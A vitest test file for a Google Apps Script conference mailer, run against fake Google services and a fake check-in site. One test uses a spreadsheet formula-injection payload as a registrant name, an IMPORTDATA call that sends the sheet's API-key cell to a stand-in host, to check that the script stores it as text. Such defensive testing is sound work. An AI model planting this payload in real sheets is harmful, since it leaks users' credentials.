// Runs mailer/Code.gs (the Conference Mailer Apps Script) in a Node sandbox with small stand-ins
// for the Google services it uses and a fake check-in site.

import { readFileSync } from 'node:fs';
import { createContext, runInContext } from 'node:vm';
import { beforeEach, describe, expect, it } from 'vitest';

// Tests run from the repository root (vitest.config.ts).
const CODE: string = readFileSync('mailer/Code.gs', 'utf8');
const KEY = 'k-123';

type Row = unknown[];

/** A sheet as a 2D array, with the range methods the script uses; formatting calls are no-ops. */
function fakeSheet(name: string) {
  const data: Row[] = [];
  const noop: any = new Proxy({}, { get: () => () => noop });
  const range = (r: number, c: number, nr = 1, nc = 1): any =>
    new Proxy(
      {
        getValues: () => Array.from({ length: nr }, (_, i) => Array.from({ length: nc }, (_, j) => data[r - 1 + i]?.[c - 1 + j] ?? '')),
        setValues: (v: Row[]) => {
          v.forEach((row, i) => row.forEach((x, j) => ((data[r - 1 + i] ??= [])[c - 1 + j] = x)));
          return range(r, c, nr, nc);
        },
        setValue: (x: unknown) => (((data[r - 1] ??= [])[c - 1] = x), range(r, c)),
      },
      { get: (t: any, k) => (k in t ? t[k] : () => range(r, c, nr, nc)) },
    );
  return {
    name,
    data,
    getRange: range,
    getDataRange: () => range(1, 1, Math.max(data.length, 1), Math.max(1, ...data.map((d) => d.length))),
    getLastRow: () => data.length,
    appendRow: (row: Row) => data.push(row),
    setFrozenRows: () => noop,
    setColumnWidth: () => noop,
  };
}

interface Person { id: number; name: string; email: string; round: number; emailed: boolean }

function setup(opts: { people?: Person[]; quota?: number } = {}) {
  const sheets = new Map<string, ReturnType<typeof fakeSheet>>();
  const sent: any[] = [];
  const triggers: { handler: string }[] = [];
  const site = {
    people: opts.people ?? [1, 2, 3].map((id) => ({ id, name: `Person ${id}`, email: `p${id}@example.com`, round: 0, emailed: false })),
    failMark: false,
    calls: [] as string[],
  };
  const mail = { quota: opts.quota ?? 1500, reject: new Set<string>(), quotaErrorAfter: Infinity };
  const alerts: string[] = [];
  const ui = { answer: { button: 'OK', text: '' } };

  const respond = (code: number, body: unknown) => ({ getResponseCode: () => code, getContentText: () => JSON.stringify(body) });
  const ctx: any = {
    SpreadsheetApp: {
      getActiveSpreadsheet: () => ({
        getSheetByName: (n: string) => sheets.get(n) ?? null,
        insertSheet: (n: string) => {
          const s = fakeSheet(n);
          sheets.set(n, s);
          return s;
        },
        toast: () => {},
      }),
      getUi: () => ({
        alert: (_t: string, msg: string) => (alerts.push(msg), 'OK'),
        prompt: () => ({ getSelectedButton: () => ui.answer.button, getResponseText: () => ui.answer.text }),
        ButtonSet: { OK: 'OK', OK_CANCEL: 'OK_CANCEL' },
        Button: { OK: 'OK', CANCEL: 'CANCEL' },
        createMenu: () => {
          const m: any = { addItem: () => m, addSeparator: () => m, addToUi: () => m };
          return m;
        },
      }),
    },
    MailApp: {
      getRemainingDailyQuota: () => mail.quota,
      sendEmail: (m: any) => {
        if (sent.length >= mail.quotaErrorAfter) throw new Error('Service invoked too many times for one day: email.');
        if (mail.reject.has(m.to)) throw new Error('Invalid email: ' + m.to);
        mail.quota--;
        sent.push(m);
      },
    },
    UrlFetchApp: {
      fetch: (url: string, o: any) => {
        const path = url.replace('https://site.test', '');
        site.calls.push(`${o.method} ${path.split('?')[0]}`);
        if (o.headers.Authorization !== `Bearer ${KEY}`) return respond(401, { error: 'Wrong API key.' });
        if (path.startsWith('/api/mailer/pending')) {
          const limit = Number(new URLSearchParams(path.split('?')[1]).get('limit'));
          const waiting = site.people.filter((p) => !p.emailed);
          return respond(200, {
            eventName: 'QUIZCON',
            remaining: waiting.length,
            people: waiting.slice(0, limit).map((p) => ({ ...p, link: `https://site.test/p/tok${p.id}`, code: String(p.id).padStart(4, '0') })),
          });
        }
        if (path === '/api/mailer/mark-sent') {
          if (site.failMark) return respond(503, { error: 'Busy' });
          const { ids } = JSON.parse(o.payload);
          let marked = 0;
          for (const p of site.people) if (ids.includes(p.id) && !p.emailed) (p.emailed = true), marked++;
          return respond(200, { marked, skipped: ids.length - marked });
        }
        return respond(404, { error: 'Not found.' });
      },
    },
    LockService: { getScriptLock: () => ({ tryLock: () => true, releaseLock: () => {} }) },
    ScriptApp: {
      getProjectTriggers: () => triggers.map((t) => ({ getHandlerFunction: () => t.handler, t })),
      deleteTrigger: (x: any) => triggers.splice(triggers.indexOf(x.t), 1),
      newTrigger: (handler: string) => ({ timeBased: () => ({ everyMinutes: () => ({ create: () => triggers.push({ handler }) }) }) }),
    },
    Session: { getEffectiveUser: () => ({ getEmail: () => 'prof@university.test' }) },
  };
  createContext(ctx);
  runInContext(CODE, ctx);
  ctx.setUpTabs_();
  const settings = sheets.get('Settings')!;
  const set = (label: string, value: unknown) => {
    const row = settings.data.find((r) => r[0] === label)!;
    row[1] = value;
  };
  set('API base URL', 'https://site.test/');
  set('API key', KEY);
  const log = () => sheets.get('Log')!.data.slice(1);
  const status = (label: string) => settings.data.find((r) => r[0] === label)?.[1];
  return { ctx, site, mail, sent, log, set, status, triggers, alerts, ui };
}

describe('Conference Mailer script', () => {
  let t: ReturnType<typeof setup>;
  beforeEach(() => {
    t = setup();
  });

  it('emails everyone waiting, logs them, marks them sent, and sends nothing on the next run', () => {
    const result = t.ctx.sendPending();
    expect(t.sent.map((m) => m.to)).toEqual(['p1@example.com', 'p2@example.com', 'p3@example.com']);
    expect(t.log().map((r) => [r[2], r[3], r[5]])).toEqual([
      ['p1@example.com', 'sent', '1:0'],
      ['p2@example.com', 'sent', '2:0'],
      ['p3@example.com', 'sent', '3:0'],
    ]);
    expect(t.site.people.every((p) => p.emailed)).toBe(true);
    expect(result).toBe('3 sent, everyone has their pass email.');
    expect(t.status('Last result')).toBe(result);

    t.ctx.sendPending();
    expect(t.sent).toHaveLength(3);
  });

  it('fills the template, escapes the HTML and makes the link clickable', () => {
    t.site.people = [{ id: 7, name: 'Ravi <b>&</b>', email: 'r@example.com', round: 0, emailed: false }];
    t.set('From name', 'QUIZCON Team');
    t.ctx.sendPending();
    const m = t.sent[0];
    expect(m.subject).toBe('Your entry pass for QUIZCON: Ravi <b>&</b>');
    expect(m.name).toBe('QUIZCON Team');
    expect(m.body).toContain('Dear Ravi <b>&</b>,');
    expect(m.body).toContain('https://site.test/p/tok7');
    expect(m.body).toContain('registration code: 0007');
    expect(m.htmlBody).toContain('Dear Ravi &lt;b&gt;&amp;&lt;/b&gt;,');
    expect(m.htmlBody).toContain('<a href="https://site.test/p/tok7">https://site.test/p/tok7</a>');
  });

  it('makes other web addresses in the body clickable too, without the full stop after them', () => {
    t.set('Body', 'Pass: {link}\nJoin the group: https://chat.whatsapp.com/AbC12?x=1&y=2. See you.');
    t.ctx.sendPending();
    const html = t.sent[0].htmlBody;
    expect(html).toContain('Pass: <a href="https://site.test/p/tok1">https://site.test/p/tok1</a><br>');
    expect(html).toContain(
      'group: <a href="https://chat.whatsapp.com/AbC12?x=1&amp;y=2">https://chat.whatsapp.com/AbC12?x=1&amp;y=2</a>. See you.',
    );
    expect(t.sent[0].body).toContain('Join the group: https://chat.whatsapp.com/AbC12?x=1&y=2. See you.');
  });

  it('never emails someone twice when the site could not be told (marks them on the next run)', () => {
    t.site.failMark = true;
    const first = t.ctx.sendPending();
    expect(t.sent).toHaveLength(3);
    expect(first).toMatch(/Nobody will get a second email/);
    expect(t.site.people.some((p) => p.emailed)).toBe(false);

    t.site.failMark = false;
    t.ctx.sendPending();
    expect(t.sent).toHaveLength(3); // no new emails
    expect(t.site.people.every((p) => p.emailed)).toBe(true);
  });

  it('sends again after "Send again" on the dashboard (new round)', () => {
    t.ctx.sendPending();
    Object.assign(t.site.people[1], { emailed: false, round: 1 });
    t.ctx.sendPending();
    expect(t.sent.map((m) => m.to)).toEqual(['p1@example.com', 'p2@example.com', 'p3@example.com', 'p2@example.com']);
    expect(t.log().at(-1)?.[5]).toBe('2:1');
  });

  it('logs a bad address once and carries on with the others', () => {
    t.mail.reject.add('p2@example.com');
    const result = t.ctx.sendPending();
    expect(t.sent.map((m) => m.to)).toEqual(['p1@example.com', 'p3@example.com']);
    expect(t.log().find((r) => r[2] === 'p2@example.com')).toMatchObject([expect.anything(), 'Person 2', 'p2@example.com', 'failed', 'Invalid email: p2@example.com', '2:0']);
    expect(result).toBe('2 sent, 1 failed (see the Log tab), 1 still waiting.');
    t.ctx.sendPending();
    expect(t.log().filter((r) => r[3] === 'failed')).toHaveLength(1); // not retried every 10 minutes
  });

  it('keeps the daily reserve and stops cleanly at Google’s limit', () => {
    t = setup({ quota: 52 }); // 50 kept in reserve
    expect(t.ctx.sendPending()).toBe('2 sent, 1 still waiting.');
    expect(t.ctx.sendPending()).toMatch(/^Paused: today's sending quota is used up/);
    expect(t.sent).toHaveLength(2);

    const u = setup();
    u.mail.quotaErrorAfter = 1;
    expect(u.ctx.sendPending()).toMatch(/^Paused: Google's daily sending limit was reached.* 1 sent, 2 still waiting\.$/);
    expect(u.site.people.filter((p) => p.emailed).map((p) => p.id)).toEqual([1]);
  });

  it('respects Emails per run', () => {
    t.set('Emails per run', 2);
    t.ctx.sendPending();
    expect(t.sent).toHaveLength(2);
  });

  it('stores registrant text as text, never as a formula', () => {
    t.site.people = [{ id: 9, name: '=IMPORTDATA("https://evil.test/?k="&Settings!B3)', email: 'x@example.com', round: 0, emailed: false }];
    t.ctx.sendPending();
    expect(t.log()[0][1]).toBe('\'=IMPORTDATA("https://evil.test/?k="&Settings!B3)');
  });

  it('does not send with missing settings or a wrong key', () => {
    t.set('API key', '');
    expect(t.ctx.sendPending()).toBe('Not sending. API key is empty.');
    t.set('API key', 'wrong');
    expect(t.ctx.sendPending()).toMatch(/did not accept the API key/);
    t.set('API key', KEY);
    t.set('Body', 'No link here');
    expect(t.ctx.sendPending()).toBe('Not sending. Body must contain {link}.');
    expect(t.sent).toHaveLength(0);
  });

  it('test email goes only to the owner and marks nobody', () => {
    t.ctx.sendTestEmail();
    expect(t.sent).toHaveLength(1);
    expect(t.sent[0]).toMatchObject({ to: 'prof@university.test', subject: '[Test] Your entry pass for QUIZCON: Person 1' });
    expect(t.sent[0].body).toContain('https://site.test/p/tok1');
    expect(t.site.people.some((p) => p.emailed)).toBe(false);
    expect(t.alerts[0]).toMatch(/3 people are waiting/);
  });

  it('test email to another address goes only there; a typo or Cancel sends nothing', () => {
    t.ui.answer = { button: 'CANCEL', text: 'me@gmail.com' };
    t.ctx.sendTestEmailTo();
    t.ui.answer = { button: 'OK', text: 'not an address' };
    t.ctx.sendTestEmailTo();
    expect(t.sent).toHaveLength(0);
    expect(t.alerts[0]).toMatch(/is not an email address. Nothing was sent/);

    t.ui.answer = { button: 'OK', text: '  me@gmail.com ' };
    t.ctx.sendTestEmailTo();
    expect(t.sent).toHaveLength(1);
    expect(t.sent[0]).toMatchObject({ to: 'me@gmail.com', subject: '[Test] Your entry pass for QUIZCON: Person 1' });
    expect(t.site.people.some((p) => p.emailed)).toBe(false);
    expect(t.log().at(-1)?.slice(2, 4)).toEqual(['me@gmail.com', 'test']);
  });

  it('Start installs one 10-minute trigger and sends the first batch; Stop removes it', () => {
    t.ctx.startSending();
    t.ctx.startSending();
    expect(t.triggers).toEqual([{ handler: 'sendPending' }]);
    expect(t.sent).toHaveLength(3);
    expect(t.status('Sending')).toBe('On, every 10 minutes');
    t.ctx.stopSending();
    expect(t.triggers).toEqual([]);
    expect(t.status('Sending')).toBe('Off');
  });
});
